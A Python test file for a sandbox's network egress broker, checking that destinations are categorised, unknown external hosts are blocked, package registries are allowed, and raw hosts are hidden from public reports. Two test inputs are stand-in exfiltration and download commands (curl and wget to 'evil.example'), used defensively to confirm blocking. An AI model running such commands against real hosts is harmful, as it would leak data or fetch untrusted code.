"""Tests for the network egress broker (Phase 13)."""

from __future__ import annotations

from pathlib import Path

from codetrials.kernel.egress_broker import (
    build_egress_report,
    categorize_destination,
    egress_policy_explanation,
    explain_network_event,
)
from codetrials.kernel.policy import compile_policy
from codetrials.kernel.runner import create_execution_cell, run_in_cell


def _repo(tmp_path: Path) -> Path:
    (tmp_path / ".codetrials" / "kernel").mkdir(parents=True)
    return tmp_path


def test_destination_categorizer() -> None:
    assert categorize_destination("pypi.org") == "package_registry"
    assert categorize_destination("github.com") == "github"
    assert categorize_destination("evil.example") == "unknown_external"
    assert categorize_destination("127.0.0.1") == "internal"


def test_unknown_external_blocked(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim", risk_tolerance="security-sensitive")
    run_in_cell(repo, "latest", "curl https://evil.example/exfil")
    report = build_egress_report(repo, cell.cell_id)
    assert report.blocked >= 1
    assert report.by_decision.get("block", 0) >= 1


def test_package_registry_allowed_when_policy_permits(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim", risk_tolerance="open-source")
    run_in_cell(repo, "latest", "curl https://pypi.org/simple/requests")
    report = build_egress_report(repo, cell.cell_id)
    categories = report.by_category
    assert "package_registry" in categories


def test_unknown_external_approval_when_configured(tmp_path: Path) -> None:
    # The default policy approval-gates unknown_external; an explicit allow path differs.
    policy = compile_policy(tmp_path, "startup")
    assert "unknown_external" in policy.network.require_approval_categories


def test_public_report_has_no_raw_host(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim", risk_tolerance="security-sensitive")
    run_in_cell(repo, "latest", "curl https://secret-host.internal.example/x")
    report = build_egress_report(repo, cell.cell_id)
    assert "secret-host.internal.example" not in str(report.to_public_dict())


def test_policy_explanation_and_event_explain(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    text = egress_policy_explanation(compile_policy(repo, "security-sensitive"))
    assert "Default: **deny**" in text
    cell = create_execution_cell(repo, backend="local-sim", risk_tolerance="security-sensitive")
    run_in_cell(repo, "latest", "wget https://evil.example/x")
    report = build_egress_report(repo, cell.cell_id)
    if report.events:
        explanation = explain_network_event(repo, cell.cell_id, report.events[0].event_id)
        assert explanation is not None
    assert explain_network_event(repo, cell.cell_id, "net_missing") is None
